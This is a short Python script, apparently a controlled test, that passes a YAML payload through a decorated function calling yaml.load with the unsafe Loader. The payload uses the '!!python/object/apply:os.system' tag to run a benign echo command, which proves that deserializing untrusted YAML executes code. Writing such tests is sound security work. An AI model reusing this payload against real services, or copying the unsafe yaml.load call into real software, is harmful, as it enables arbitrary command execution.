import yaml


print("Starting controlled decorator + PyYAML test...")


def vulnerable_wrapper(function):
    def wrapped(payload):
        print("DECORATOR_WRAPPER: calling decorated function")
        return function(payload)

    return wrapped


@vulnerable_wrapper
def process(payload):
    print("DECORATED_FUNCTION: calling yaml.load")
    return yaml.load(payload, Loader=yaml.Loader)


print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/apply:os.system ["echo RUNTIME_VULNERABLE_BEHAVIOR_CONFIRMED"]
"""

print("Calling decorated function...")

result = process(payload)

print("\nRUNTIME_REACHED: decorator -> yaml.load")
print("yaml.load returned:", result)
